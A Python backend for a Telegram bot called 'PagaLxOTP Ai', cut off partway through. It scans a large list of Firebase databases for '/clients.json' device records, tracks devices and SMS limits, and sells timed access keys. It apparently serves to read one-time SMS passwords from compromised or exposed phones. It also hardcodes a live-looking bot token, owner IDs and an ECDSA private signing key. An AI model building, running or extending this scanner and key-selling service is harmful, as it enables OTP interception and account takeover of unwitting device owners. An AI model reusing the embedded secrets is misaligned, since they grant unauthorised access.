#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
================================================================================
 PagaLxOTP Ai  ·  PREMIUM EDITION  (v11)
================================================================================
 Branding
 --------
   Name    : PagaLxOTP Ai
   Bot     : @PagaLOtpAi
   Owner   : 𝙏𝙃𝙀 𝙀𝙍𝙀𝙉 𝙀𝙍𝘼  (@TheErenEra)
   Owner ID: 8174936562

 Run
 ---
   pip install -r requirements.txt
   python3 app.py
================================================================================
"""

from __future__ import annotations

import asyncio
import base64
import gc
import hashlib
import hmac
import json
import os
import random
import re
import secrets
import string
import sys
import threading
import time
from datetime import datetime, timezone
from urllib.parse import quote
from urllib.request import Request as _UrlReq, urlopen as _urlopen
from concurrent.futures import ThreadPoolExecutor, as_completed

try:
    from flask import Flask, jsonify, request, send_file, send_from_directory, Response
except Exception:  # pragma: no cover
    print("flask is missing ->  pip install flask aiohttp")
    raise SystemExit(1)

try:
    import aiohttp
except Exception:  # pragma: no cover
    print("aiohttp is missing ->  pip install aiohttp")
    raise SystemExit(1)

import rich_ext
import rich_ui
import admin_ext
import fleet_ext


# ==============================================================================
#  CONFIG
# ==============================================================================

BASE_DIR = os.path.dirname(os.path.abspath(__file__))
DATA_DIR = os.environ.get("DATA_DIR") or os.path.join(BASE_DIR, "data")

BOT_TOKEN = os.environ.get(
    "BOT_TOKEN",
    "9295946663:AAHDm8uOTkY9AWvNzQZQDWqZaHYKazA78lM"
).strip()

OWNER_ID = int(os.environ.get("OWNER_ID", "8174936562") or 0)

OWNER_IDS: list[int] = []


def _parse_ids(raw) -> list[int]:
    out: list[int] = []
    for part in re.split(r"[,\s;|]+", str(raw or "")):
        part = part.strip().lstrip("@")
        if not part:
            continue
        try:
            v = int(part)
        except ValueError:
            continue
        if v > 0 and v not in out:
            out.append(v)
    return out


for _raw in (os.environ.get("OWNER_IDS", ""),
             os.environ.get("OWNER_ID", "8174936562"),
             "6652975223",
             "9071507112"):
    for _v in _parse_ids(_raw):
        if _v not in OWNER_IDS:
            OWNER_IDS.append(_v)
if OWNER_ID and OWNER_ID not in OWNER_IDS:
    OWNER_IDS.insert(0, OWNER_ID)

_PANEL_REF = None


def is_owner(uid) -> bool:
    try:
        uid = int(uid or 0)
    except (TypeError, ValueError):
        return False
    if not uid:
        return False
    if uid in OWNER_IDS:
        return True
    panel = _PANEL_REF
    if panel is not None:
        try:
            return bool(panel.is_owner(uid))
        except Exception:
            return False
    return False

BRAND = "PagaLxOTP Ai"
BRAND_USER = "@PagaLOtpAi"
BRAND_OWNER = "𝙏𝙃𝙀 𝙀𝙍𝙀𝙉 𝙀𝙍𝘼"
BRAND_OWNER_USER = "@TheErenEra"
OPEN_APP_URL = os.environ.get("OPEN_APP_URL",
                              "https://t.me/PagaLOtpAiBot/OtpAi")

APP_VERSION = "33"
PORT = int(os.environ.get("PORT", "8080"))
PUBLIC_URL = (os.environ.get("PUBLIC_URL", "") or "").rstrip("/")
WEBAPP_URL = (os.environ.get("WEBAPP_URL", "") or "").rstrip("/")
_STALE_APP_HOST = "--"
MINIAPP_URL = (os.environ.get("MINIAPP_URL", "") or "----").rstrip("/")
if _STALE_APP_HOST in MINIAPP_URL:
    MINIAPP_URL = "---------"

FIREBASE_ROOT = "https://pagal-ai-maki-default-rtdb.firebaseio.com"
KEY_MIRROR = (os.environ.get("KEY_MIRROR", "")
              or (FIREBASE_ROOT + "/qxo_keys")).rstrip("/")
NODE_MIRROR = (os.environ.get("NODE_MIRROR", "")
               or (FIREBASE_ROOT + "/qxo_nodes")).rstrip("/")
FLEET_NS = (os.environ.get("FLEET_NS") or "qx7f3a").strip("/")

NODE_SYNC_SECONDS = int(os.environ.get("NODE_SYNC_SECONDS", "20"))
SCAN_INTERVAL = int(os.environ.get("SCAN_INTERVAL", "600"))
FREE_HOURS = float(os.environ.get("FREE_HOURS", "3"))
MAX_NODES = int(os.environ.get("MAX_NODES", "30000"))
MAX_DEVICES = int(os.environ.get("MAX_DEVICES", "12000"))
MAX_PER_NODE = int(os.environ.get("MAX_PER_NODE", "400"))
NODE_TIMEOUT = float(os.environ.get("NODE_TIMEOUT", "9"))
SCAN_CONCURRENCY = int(os.environ.get("SCAN_CONCURRENCY", "6"))
SMS_LIMIT = int(os.environ.get("SMS_LIMIT", "60"))
REF_BONUS_MINUTES = int(os.environ.get("REF_BONUS_MINUTES", "30"))
TOKEN_TTL_HOURS = 12
DEFAULT_BOT_USERNAME = os.environ.get("BOT_USERNAME", "PagaLOtpAi")

MIRROR_PUBLISH = os.environ.get("MIRROR_PUBLISH", "1") == "1"
FLEET_PUBLISH = os.environ.get("FLEET_PUBLISH",
                               "1" if MIRROR_PUBLISH else "0")

NODES_FILE = os.path.join(DATA_DIR, "nodes.json")
HEALTH_FILE = os.path.join(DATA_DIR, "node_health.json")
BUILTIN_FILE = os.path.join(BASE_DIR, "builtin_nodes.txt")
KEYS_FILE = os.path.join(DATA_DIR, "keys.json")
USERS_FILE = os.path.join(DATA_DIR, "users.json")
SECRET_FILE = os.path.join(DATA_DIR, "secret.key")
INDEX_FILE = os.path.join(BASE_DIR, "index.html")

os.makedirs(DATA_DIR, exist_ok=True)


def log(msg: str) -> None:
    print("[%s] %s" % (datetime.now().strftime("%H:%M:%S"), msg), flush=True)


# ==============================================================================
#  BACKUP
# ==============================================================================

BACKUP_CFG_FILE = os.path.join(DATA_DIR, "backup.json")
BACKUP_MEMBERS = ("nodes.json", "keys.json", "users.json", "panel.db",
                  "bot.json", "rich.json", "ui.json")
BACKUP_DEFAULT_HOURS = float(os.environ.get("BACKUP_HOURS", "3") or 3)
BACKUP_KEEP = 8


def backup_cfg() -> dict:
    cfg = _read_json(BACKUP_CFG_FILE, {}) or {}
    if not isinstance(cfg, dict):
        cfg = {}
    cfg.setdefault("hours", BACKUP_DEFAULT_HOURS)
    cfg.setdefault("enabled", True)
    cfg.setdefault("last", 0.0)
    cfg.setdefault("last_ok", 0.0)
    cfg.setdefault("sent", 0)
    cfg.setdefault("errors", 0)
    return cfg


def backup_cfg_set(**kw) -> dict:
    with _lock:
        cfg = backup_cfg()
        cfg.update({k: v for k, v in kw.items() if v is not None})
        _write_json(BACKUP_CFG_FILE, cfg)
        return cfg


def backup_hours() -> float:
    try:
        return max(0.25, float(backup_cfg().get("hours") or BACKUP_DEFAULT_HOURS))
    except (TypeError, ValueError):
        return BACKUP_DEFAULT_HOURS


def backup_targets() -> list[int]:
    cfg = backup_cfg()
    out: list[int] = []
    for v in list(cfg.get("chat_ids") or []) + list(OWNER_IDS):
        try:
            v = int(v)
        except (TypeError, ValueError):
            continue
        if v and v not in out:
            out.append(v)
    return out


def next_backup_at() -> float:
    cfg = backup_cfg()
    last = float(cfg.get("last") or 0.0)
    if not last:
        return time.time() + backup_hours() * 3600
    return last + backup_hours() * 3600


def build_backup_zip(label: str = "auto") -> str:
    import zipfile
    folder = os.path.join(DATA_DIR, "backups")
    os.makedirs(folder, exist_ok=True)
    stamp = datetime.now().strftime("%Y%m%d-%H%M%S")
    out = os.path.join(folder, "PAGALX-DB-%s-%s.zip" % (label, stamp))
    with zipfile.ZipFile(out, "w", zipfile.ZIP_DEFLATED) as z:
        for name in BACKUP_MEMBERS:
            p = os.path.join(DATA_DIR, name)
            if os.path.isfile(p):
                z.write(p, name)
        z.writestr(
            "RESTORE.txt",
            "PagaLxOTP Ai - database snapshot\n"
            "=================================\n\n"
            "Owner: 𝙏𝙃𝙀 𝙀𝙍𝙀𝙉 𝙀𝙍𝘼 (@TheErenEra)\n"
            "Bot:   @PagaLOtpAi\n\n"
            "Automatic snapshot taken %s\n\n"
            "To restore: send this .zip back to the bot as a document.\n"
            "The bot unpacks it over data/ and restarts with the old records.\n"
            % stamp)
    try:
        olds = sorted(
            (os.path.join(folder, f) for f in os.listdir(folder)
             if f.startswith("PAGALX-DB-") and f.endswith(".zip")),
            key=os.path.getmtime)
        for p in olds[:-BACKUP_KEEP]:
            os.remove(p)
    except Exception:
        pass
    return out


async def send_backup_doc(chat_id: int, path: str, caption: str = "") -> dict:
    import aiohttp
    sess = await http()
    url = API_BASE + "sendDocument"
    form = aiohttp.FormData()
    form.add_field("chat_id", str(chat_id))
    if caption:
        form.add_field("caption", caption[:1000])
        form.add_field("parse_mode", "HTML")
    with open(path, "rb") as fh:
        form.add_field("document", fh, filename=os.path.basename(path))
        try:
            async with sess.post(url, data=form, proxy=outbound_proxy(),
                                 timeout=aiohttp.ClientTimeout(total=300)) as resp:
                return await resp.json(content_type=None)
        except Exception as exc:
            return {"ok": False, "description": str(exc)}


def backup_caption(label: str = "auto") -> str:
    size = 0
    for name in BACKUP_MEMBERS:
        p = os.path.join(DATA_DIR, name)
        try:
            size += os.path.getsize(p)
        except Exception:
            pass
    return ("%s <b>%s \u2014 DATABASE BACKUP</b>\n%s\n<blockquote>"
            "every %sh - automatic\n"
            "users <b>%d</b> - keys <b>%d</b>\n"
            "size <code>%.1f KB</code>\n\n"
            "send this file back to the bot to restore.</blockquote>") % (
        pe("dir", "\U0001f4c1"), BRAND, RULE, backup_hours(),
        len(load_users()), len(load_keys()), size / 1024.0)


def run_backup_now(label: str = "manual") -> list[int]:
    path = build_backup_zip(label)
    got: list[int] = []
    try:
        caption = backup_caption(label)
        for uid in backup_targets():
            try:
                res = run_coro(send_backup_doc(uid, path, caption), timeout=300)
            except Exception as exc:
                log("backup -> %s error: %s" % (uid, exc))
                continue
            if res.get("ok"):
                got.append(uid)
            else:
                log("backup -> %s failed: %s"
                    % (uid, str(res.get("description"))[:140]))
    finally:
        try:
            os.remove(path)
        except Exception:
            pass
    cfg = backup_cfg()
    if got:
        backup_cfg_set(last=time.time(), last_ok=time.time(),
                       sent=int(cfg.get("sent") or 0) + len(got),
                       retry_at=0)
    else:
        backup_cfg_set(errors=int(cfg.get("errors") or 0) + 1,
                       retry_at=time.time() + 900)
    return got


def backup_worker():
    time.sleep(30)
    while True:
        try:
            cfg = backup_cfg()
            if not cfg.get("enabled", True):
                time.sleep(300)
                continue
            last = float(cfg.get("last") or 0.0)
            retry_at = float(cfg.get("retry_at") or 0.0)
            now = time.time()
            if retry_at and retry_at > now:
                wait = retry_at - now
            elif not last:
                wait = backup_hours() * 3600
            else:
                wait = last + backup_hours() * 3600 - now
            if wait > 0:
                time.sleep(min(max(wait, 20), 1800))
                continue
            log("auto backup: starting")
            got = run_backup_now("auto")
            log("auto backup: delivered to %d chat(s)" % len(got))
        except Exception as exc:
            log("auto backup failed: %s" % exc)
            time.sleep(900)


# ==============================================================================
#  STORAGE
# ==============================================================================

_lock = threading.RLock()


def _read_json(path: str, default):
    try:
        with open(path, "r", encoding="utf-8") as fh:
            return json.load(fh)
    except Exception:
        return default


def _write_json(path: str, payload) -> None:
    tmp = path + ".tmp"
    try:
        with open(tmp, "w", encoding="utf-8") as fh:
            json.dump(payload, fh, ensure_ascii=False, indent=1)
        os.replace(tmp, path)
    except Exception as exc:
        log("write failed %s: %s" % (path, exc))

CFG_FILE = os.path.join(DATA_DIR, "config.json")
CFG_TYPES = {"FREE_HOURS": float, "REF_BONUS_MINUTES": int, "MAX_NODES": int,
             "MAX_DEVICES": int, "SMS_LIMIT": int, "MAINTENANCE": str,
             "MAINT_MSG": str}


def get_cfg() -> dict:
    data = _read_json(CFG_FILE, {})
    return data if isinstance(data, dict) else {}


def set_cfg(key: str, value) -> None:
    data = get_cfg()
    data[str(key)] = value
    _write_json(CFG_FILE, data)
    if key in CFG_TYPES:
        try:
            globals()[key] = CFG_TYPES[key](value)
        except Exception:
            pass


def load_cfg() -> None:
    for k, v in get_cfg().items():
        if k in CFG_TYPES:
            try:
                globals()[k] = CFG_TYPES[k](v)
            except Exception:
                pass


load_cfg()


def _secret() -> bytes:
    if os.path.exists(SECRET_FILE):
        try:
            raw = open(SECRET_FILE, "rb").read().strip()
            if raw:
                return raw
        except Exception:
            pass
    raw = secrets.token_hex(32).encode()
    try:
        with open(SECRET_FILE, "wb") as fh:
            fh.write(raw)
    except Exception:
        pass
    return raw


SECRET = _secret()


# ==============================================================================
#  NODES
# ==============================================================================

BUILTIN_NODES: list[str] = [
    "https://yadav-jii-85ec1-default-rtdb.asia-southeast1.firebasedatabase.app",
    "https://rex-3-68f54-default-rtdb.asia-southeast1.firebasedatabase.app",
    "https://shiva-78179-default-rtdb.firebaseio.com",
    "https://laxmimata-6f259-default-rtdb.firebaseio.com",
    "https://fir-ef55b-default-rtdb.firebaseio.com",
]


def normalize_node(url: str) -> str:
    u = (url or "").strip().strip('",\'')
    if not u:
        return ""
    if not u.startswith("http"):
        if "." in u and "/" not in u.split(".")[0]:
            u = "https://" + u
        else:
            return ""
    u = u.split("?")[0].split("#")[0]
    u = u.rstrip("/")
    u = re.sub(r"\.json$", "", u, flags=re.I)
    if "firebaseio.com" not in u and "firebasedatabase.app" not in u:
        return ""
    return u


def node_id(url: str) -> str:
    return hashlib.sha1(url.encode()).hexdigest()[:10]


def node_label(url: str) -> str:
    host = re.sub(r"^https?://", "", url).split("/")[0]
    return host.split(".")[0][:22]


def _builtin_seed() -> list[str]:
    out: list[str] = []
    try:
        with open(BUILTIN_FILE, encoding="utf-8", errors="ignore") as fh:
            for line in fh:
                u = normalize_node(line.strip())
                if u:
                    out.append(u)
    except Exception:
        pass
    return list(dict.fromkeys(out))


def load_nodes() -> list[str]:
    with _lock:
        data = _read_json(NODES_FILE, None)
        if not isinstance(data, list) or not data:
            data = [normalize_node(u) for u in BUILTIN_NODES]
            data += _builtin_seed()
            data = [u for u in dict.fromkeys(data) if u]
            _write_json(NODES_FILE, data)
        return [u for u in data if u]


def save_nodes(nodes: list[str]) -> None:
    with _lock:
        _write_json(NODES_FILE, list(dict.fromkeys(nodes)))
    try:
        mirror_publish_nodes(force=True)
    except Exception:
        pass


def add_nodes(urls: list[str]) -> tuple[int, int]:
    have = load_nodes()
    seen = set(have)
    added = 0
    for raw in urls:
        u = normalize_node(raw)
        if u and u not in seen and len(have) < MAX_NODES:
            have.append(u)
            seen.add(u)
            added += 1
    if added:
        save_nodes(have)
    return added, len(have)


def remove_node(url: str) -> bool:
    nodes = load_nodes()
    u = normalize_node(url)
    if u in nodes:
        nodes.remove(u)
        save_nodes(nodes)
        nid = node_id(u)
        with _cache_lock:
            dead_ids = [k for k, d in _cache["devices"].items()
                        if d.get("node") == nid]
            for k in dead_ids:
                _cache["devices"].pop(k, None)
            _cache["nodes"].pop(u, None)
            _cache["node_count"] = len(nodes)
        return True
    return False


_health: dict = {}
MAX_SCAN_NODES = int(os.environ.get("MAX_SCAN_NODES", "600"))
VERIFY_CONCURRENCY = int(os.environ.get("VERIFY_CONCURRENCY", "16"))
VERIFY_TTL = int(os.environ.get("VERIFY_TTL", str(6 * 3600)))


def load_health() -> dict:
    global _health
    if _health:
        return _health
    data = _read_json(HEALTH_FILE, {})
    _health = data if isinstance(data, dict) else {}
    return _health


def save_health() -> None:
    with _lock:
        _write_json(HEALTH_FILE, _health)


def health_of(url: str) -> dict:
    return load_health().get(normalize_node(url)) or {}


def live_nodes(limit: int = 0) -> list[str]:
    nodes = load_nodes()
    try:
        fh = getattr(FLEET, "health", None) if FLEET is not None else None
    except Exception:
        fh = None
    if fh:
        alive = [(fh.get(u) or [0])[0] for u in nodes]
        ranked = [u for u, n in sorted(zip(nodes, alive), key=lambda p: -p[1])
                  if n > 0]
        if ranked:
            return ranked[:(limit or MAX_SCAN_NODES)]
    h = load_health()
    ranked = sorted(((h.get(u, {}).get("n") or 0), u) for u in nodes)
    live = [u for n, u in reversed(ranked) if n > 0]
    cap = limit or MAX_SCAN_NODES
    if live:
        return live[:cap]
    return nodes[:cap]


def _probe_node(url: str):
    try:
        req = _UrlReq(url.rstrip("/") + "/clients.json?shallow=true",
                      headers={"User-Agent": "Mozilla/5.0 (compatible; QXP/1.0)"})
        with _urlopen(req, timeout=NODE_TIMEOUT) as r:
            raw = r.read(800000)
        j = json.loads(raw or b"null")
        return url, (len(j) if isinstance(j, dict) else 0)
    except Exception:
        return url, 0


def verify_pass(budget: float = 240.0) -> int:
    h = load_health()
    now = time.time()
    todo = [u for u in load_nodes() if now - (h.get(u, {}).get("at") or 0) > VERIFY_TTL]
    todo.sort(key=lambda u: h.get(u, {}).get("at") or 0)
    if not todo:
        return 0
    started = time.time()
    done = 0
    live = sum(1 for v in h.values() if (v.get("n") or 0) > 0)
    ex = ThreadPoolExecutor(max_workers=VERIFY_CONCURRENCY)
    try:
        futures = [ex.submit(_probe_node, u) for u in todo]
        for fut in as_completed(futures):
            try:
                url, n = fut.result()
            except Exception:
                continue
            if n:
                live += 1
            h[url] = {"n": n, "at": time.time()}
            done += 1
            if done % 400 == 0:
                save_health()
                log("node verify %d/%d · live %d" % (done, len(todo), live))
                try:
                    mirror_publish_nodes(force=True)
                except Exception:
                    pass
            if time.time() - started > budget:
                break
    finally:
        ex.shutdown(wait=False, cancel_futures=True)
    save_health()
    try:
        mirror_publish_nodes(force=True)
    except Exception:
        pass
    log("node verify pass done · %d probed · live %d" % (done, live))
    return done


def verify_worker():
    while True:
        try:
            if verify_pass() == 0:
                time.sleep(600)
        except Exception as exc:
            log("verify worker: %s" % str(exc)[:120])
            time.sleep(120)


def extract_nodes(text: str) -> list[str]:
    if not text:
        return []
    found = re.findall(r"https?://[^\s\"'<>,\)\]]+", text)
    found += re.findall(
        r"(?<![.\w\-/])((?:[a-z0-9][a-z0-9\-]{0,62}\.)+"
        r"(?:firebaseio\.com|firebasedatabase\.app))", text, flags=re.I)
    out = []
    for f in found:
        n = normalize_node(f)
        if n:
            out.append(n)
    return list(dict.fromkeys(out))


# ==============================================================================
#  ACCESS KEYS  (ECDSA P-256)
# ==============================================================================

_P  = 0xffffffff00000001000000000000000000000000ffffffffffffffffffffffff
_A  = _P - 3
_GX = 0x6b17d1f2e12c4247f8bce6e563a440f277037d812deb33a0f4a13945d898c296
_GY = 0x4fe342e2fe1a7f9b8ee7eb4a7c0f9e162bce33576b315ececbb6406837bf51f5
_N  = 0xffffffff00000000ffffffffffffffffbce6faada7179e84f3b9cac2fc632551

KEY_D = 71015269194481936658016878186621368878975748151752812174884342578703809423896
KEY_X = 81299042561116913826647592387909311852524929520173740871798560934805046521560
KEY_Y = 6306268429851906831219344663902591641466932252886010588025624728760367124262


def _ec_add(p, q):
    if p is None:
        return q
    if q is None:
        return p
    x1, y1 = p
    x2, y2 = q
    if x1 == x2 and (y1 + y2) % _P == 0:
        return None
    if p == q:
        lam = (3 * x1 * x1 + _A) * pow(2 * y1, -1, _P) % _P
    else:
        lam = (y2 - y1) * pow(x2 - x1, -1, _P) % _P
    x3 = (lam * lam - x1 - x2) % _P
    return (x3, (lam * (x1 - x3) - y1) % _P)


def _ec_mul(k, pt=(_GX, _GY)):
    res = None
    while k:
        if k & 1:
            res = _ec_add(res, pt)
        pt = _ec_add(pt, pt)
        k >>= 1
    return res


def _ecdsa_sign(msg: bytes) -> bytes:
    z = int.from_bytes(hashlib.sha256(msg).digest(), "big")
    while True:
        k = secrets.randbelow(_N - 1) + 1
        r = _ec_mul(k)[0] % _N
        if not r:
            continue
        s = pow(k, -1, _N) * (z + r * KEY_D) % _N
        if s:
            return r.to_bytes(32, "big") + s.to_bytes(32, "big")


def _b64u(raw: bytes) -> str:
    return base64.urlsafe_b64encode(raw).decode().rstrip("=")


def mint_token(uid: int, hours: float, exp: int) -> str:
    payload = "%d.%d.%s" % (int(uid), int(exp), ("%g" % float(hours)))
    body = payload.encode()
    return "QXO1." + _b64u(body) + "." + _b64u(_ecdsa_sign(body))


def decode_token(token: str) -> dict:
    raw = str(token or "").strip()
    if raw.startswith("QXO1."):
        raw = raw[5:]
    try:
        head = raw.split(".")[0]
        head += "=" * (-len(head) % 4)
        text = base64.urlsafe_b64decode(head).decode()
        uid, exp, hours = text.split(".")
        return {"uid": int(uid), "exp": int(exp), "hours": float(hours)}
    except Exception:
        return {}


def is_token(value: str) -> bool:
    return str(value or "").strip().startswith("QXO1.")


# ==============================================================================
#  USERS + KEYS
# ==============================================================================

KEY_ALPHABET = "ABCDEFGHJKLMNPQRSTUVWXYZ23456789"


def new_key_string() -> str:
    raw = "".join(random.choice(KEY_ALPHABET) for _ in range(16))
    return "-".join(raw[i:i + 4] for i in range(0, 16, 4))


def normalize_key(key: str) -> str:
    if is_token(key):
        return str(key).strip()
    raw = "".join(ch for ch in str(key or "").upper() if ch.isalnum())
    if len(raw) == 16:
        return "-".join(raw[i:i + 4] for i in range(0, 16, 4))
    return str(key or "").strip().upper()


def load_keys() -> dict:
    with _lock:
        data = _read_json(KEYS_FILE, {})
        return data if isinstance(data, dict) else {}


def save_keys(db: dict) -> None:
    with _lock:
        _write_json(KEYS_FILE, db)


def load_users() -> dict:
    with _lock:
        data = _read_json(USERS_FILE, {})
        return data if isinstance(data, dict) else {}


def save_users(db: dict) -> None:
    with _lock:
        _write_json(USERS_FILE, db)


def get_user(uid: int) -> dict:
    users = load_users()
    rec = users.get(str(uid))
    if not isinstance(rec, dict):
        rec = None
    return rec or {}


def upsert_user(uid: int, **fields) -> dict:
    users = load_users()
    rec = users.get(str(uid))
    if not isinstance(rec, dict):
        rec = {"uid": int(uid), "created_at": time.time(), "access_started_at": 0.0,
               "hours": FREE_HOURS, "banned": False, "username": "",
               "first_name": "", "referred_by": 0, "refs": []}
    rec.update(fields)
    users[str(uid)] = rec
    save_users(users)
    return rec


def current_key(uid: int) -> str:
    st = access_state(uid)
    hours = float(st.get("hours") or FREE_HOURS)
    remaining = float(st.get("remaining") or hours * 3600.0)
    if st.get("started") and not st.get("valid"):
        remaining = 0.0
    return mint_token(uid, hours, int(time.time() + max(0.0, remaining)))


def _key_hash(key: str) -> str:
    raw = "".join(ch for ch in str(key or "").upper() if ch.isalnum())
    return hashlib.sha256(raw.encode()).hexdigest()


def access_id(key: str, uid: int = 0) -> str:
    raw = str(key or "").strip()
    if raw.startswith("QXO1."):
        info = decode_token(raw)
        u = int(info.get("uid") or uid or 0)
        if u:
            return "u%d" % u
    if not raw and uid:
        return "u%d" % int(uid)
    return _key_hash(normalize_key(raw))


def access_uid(aid: str) -> int:
    s = str(aid or "").strip()
    if s.startswith("u") and s[1:].isdigit():
        return int(s[1:])
    return 0


def mirror_publish(key: str, hours: float = FREE_HOURS,
                   revoked: bool = False) -> None:
    if not MIRROR_PUBLISH or not KEY_MIRROR:
        return
    h = _key_hash(key)
    body = json.dumps({"h": float(hours or FREE_HOURS),
                       "r": bool(revoked)}).encode()
    url = "%s/%s.json" % (KEY_MIRROR.rstrip("/"), h)

    def _go():
        try:
            req = _UrlReq(url, data=body, method="PUT",
                          headers={"Content-Type": "application/json"})
            with _urlopen(req, timeout=8) as r:
                r.read()
        except Exception as e:
            log("mirror publish failed for %s: %s" % (key, e))

    threading.Thread(target=_go, daemon=True).start()


def mirror_backfill() -> None:
    if not MIRROR_PUBLISH:
        return
    try:
        db = load_keys()
    except Exception:
        return
    n = 0
    for rec in db.values():
        k = rec.get("key")
        if not k:
            continue
        mirror_publish(k, rec.get("hours") or FREE_HOURS,
                       bool(rec.get("revoked")))
        n += 1
        if n % 40 == 0:
            time.sleep(0.4)
    if n:
        log("mirror backfill: %d keys published" % n)


_node_sync = {"sig": "", "at": 0.0}


def mirror_node_list(limit_live: int = 1200, limit_new: int = 250) -> list[str]:
    nodes = load_nodes()
    h = getattr(FLEET, "health", None) or load_health()
    live, unknown = [], []
    for u in nodes:
        rec = h.get(u)
        if rec is None:
            unknown.append(u)
        elif (rec.get("n") or 0) > 0:
            live.append((rec.get("n") or 0, u))
    live.sort(key=lambda x: -x[0])
    out = [u for _, u in live[:limit_live]]
    if len(out) < 400:
        seen = set(out)
        for u in unknown:
            if len(out) >= limit_live + limit_new:
                break
            if u not in seen:
                out.append(u)
    return out


def mirror_publish_nodes(force: bool = False, wait: bool = False) -> bool:
    if not MIRROR_PUBLISH or not NODE_MIRROR:
        return False
    try:
        nodes = mirror_node_list()
    except Exception:
        return False
    payload = {"_at": int(time.time())}
    for u in nodes:
        payload[node_id(u)] = u
    blob = json.dumps(payload, sort_keys=True)
    sig = hashlib.sha1(blob.encode()).hexdigest()
    if not force and sig == _node_sync["sig"]:
        return False
    _node_sync["sig"] = sig
    _node_sync["at"] = time.time()
    url = NODE_MIRROR + ".json"

    def _go():
        try:
            req = _UrlReq(url, data=blob.encode(), method="PUT",
                          headers={"Content-Type": "application/json"})
            with _urlopen(req, timeout=12) as r:
                r.read()
            log("node mirror: %d nodes published" % len(nodes))
        except Exception as e:
            _node_sync["sig"] = ""
            log("node mirror publish failed: %s" % str(e)[:120])

    if wait:
        _go()
    else:
        threading.Thread(target=_go, daemon=True).start()
    return True


def node_mirror_worker():
    while True:
        try:
            if MIRROR_PUBLISH:
                mirror_publish_nodes()
        except Exception:
            pass
        time.sleep(max(5, NODE_SYNC_SECONDS))


def display_key(uid: int) -> str:
    uid = int(uid or 0)
    rec = get_user(uid)
    dkey = normalize_key(rec.get("dkey") or "")
    if dkey and find_key(dkey):
        return dkey
    db = load_keys()
    for _ in range(8):
        cand = new_key_string()
        if cand not in db:
            dkey = cand
            break
    else:
        dkey = new_key_string()
    db[dkey] = {
        "key": dkey, "user_id": uid,
        "username": (rec.get("username") or "").lstrip("@"),
        "hours": float(rec.get("hours") or FREE_HOURS),
        "kind": "free", "created_at": time.time(), "device": "",
        "revoked": False, "uses": 0, "last_used": 0.0, "alias": True,
    }
    save_keys(db)
    upsert_user(uid, dkey=dkey)
    mirror_publish(dkey, float(rec.get("hours") or FREE_HOURS))
    return dkey


def issue_key(uid: int, username: str = "", hours: float = FREE_HOURS,
              kind: str = "free", force: bool = False) -> dict:
    db = load_keys()
    if not force:
        for rec in db.values():
            if (int(rec.get("user_id") or 0) == int(uid)
                    and not rec.get("revoked")
                    and rec.get("kind") == kind):
                return rec
    key = current_key(uid)
    rec = {
        "key": key, "user_id": int(uid or 0),
        "username": (username or "").lstrip("@"),
        "hours": float(hours), "kind": kind,
        "created_at": time.time(), "device": "",
        "revoked": False, "uses": 0, "last_used": 0.0,
    }
    db[key] = rec
    save_keys(db)
    mirror_publish(key, float(hours))
    return rec


GHOST_BASE = 780000000


def ghost_uid() -> int:
    users = load_users()
    n = GHOST_BASE
    while str(n) in users:
        n += 1
    return n


def make_custom_key(hours: float, note: str = "", bound_uid: int = 0) -> dict:
    hours = max(0.5, min(24.0 * 365, float(hours or FREE_HOURS)))
    uid = int(bound_uid or 0) or ghost_uid()
    upsert_user(uid, hours=hours, access_started_at=0.0, plan="custom",
                custom=True, note=(note or "")[:60], first_name="Custom Key")
    db = load_keys()
    key = new_key_string()
    for _ in range(10):
        if key not in db:
            break
        key = new_key_string()
    rec = {
        "key": key, "user_id": uid, "username": "",
        "hours": hours, "kind": "custom", "created_at": time.time(),
        "device": "", "revoked": False, "uses": 0, "last_used": 0.0,
        "note": (note or "")[:60], "created_by": int(OWNER_ID or 0),
    }
    db[key] = rec
    save_keys(db)
    upsert_user(uid, key=key, dkey=key)
    mirror_publish(key, hours)
    log("custom key %s (%.1fh) -> uid %d" % (key, hours, uid))
    return rec


def custom_keys(limit: int = 8) -> list[dict]:
    db = load_keys()
    rows = [r for r in db.values() if r.get("kind") == "custom"]
    rows.sort(key=lambda r: float(r.get("created_at") or 0.0), reverse=True)
    return rows[:limit]


def key_status(rec: dict) -> str:
    if rec.get("revoked"):
        return "revoked"
    st = access_state(int(rec.get("user_id") or 0))
    if not st.get("started"):
        return "unused"
    return "active" if st.get("valid") else "expired"


def revoke_key(key: str) -> bool:
    db = load_keys()
    canon = normalize_key(key)
    if canon not in db:
        return False
    db[canon]["revoked"] = True
    db[canon]["revoked_at"] = time.time()
    save_keys(db)
    mirror_publish(canon, db[canon].get("hours") or FREE_HOURS, revoked=True)
    return True


def find_key(key: str) -> dict | None:
    db = load_keys()
    canon = normalize_key(key)
    if canon in db:
        return db[canon]
    if is_token(canon):
        return None
    fp = "".join(ch for ch in canon if ch.isalnum())
    for k, v in db.items():
        if "".join(ch for ch in k if ch.isalnum()) == fp:
            return v
    return None


def user_expiry(rec: dict) -> float:
    start = float(rec.get("access_started_at") or 0.0)
    hours = float(rec.get("hours") or FREE_HOURS)
    if not start:
        return 0.0
    return start + hours * 3600.0


def start_access(uid: int) -> dict:
    rec = get_user(uid)
    if not rec:
        rec = upsert_user(uid)
    if not float(rec.get("access_started_at") or 0.0):
        rec = upsert_user(uid, access_started_at=time.time(),
                          hours=float(rec.get("hours") or FREE_HOURS))
    return rec


def access_state(uid: int) -> dict:
    rec = get_user(uid)
    if is_owner(uid):
        return {"known": True, "valid": True, "remaining": FREE_HOURS * 3600.0,
                "started": True, "banned": False, "hours": FREE_HOURS}
    if not rec:
        return {"known": False, "valid": False, "remaining": 0.0,
                "started": False, "banned": False, "hours": FREE_HOURS}
    if rec.get("banned"):
        return {"known": True, "valid": False, "remaining": 0.0, "started": True,
                "banned": True, "hours": float(rec.get("hours") or FREE_HOURS)}
    start = float(rec.get("access_started_at") or 0.0)
    if not start:
        return {"known": True, "valid": True,
                "remaining": float(rec.get("hours") or FREE_HOURS) * 3600.0,
                "started": False, "banned": False,
                "hours": float(rec.get("hours") or FREE_HOURS)}
    remaining = user_expiry(rec) - time.time()
    return {"known": True, "valid": remaining > 0, "remaining": max(0.0, remaining),
            "started": True, "banned": False,
            "hours": float(rec.get("hours") or FREE_HOURS)}


def extend_user(uid: int, minutes: float) -> bool:
    rec = get_user(uid)
    if not rec:
        return False
    hours = min(FREE_HOURS,
                float(rec.get("hours") or FREE_HOURS) + float(minutes) / 60.0)
    fields = {"hours": round(hours, 4)}
    if not rec.get("access_started_at"):
        fields["access_started_at"] = time.time()
    upsert_user(uid, **fields)
    return True


def reset_user(uid: int) -> bool:
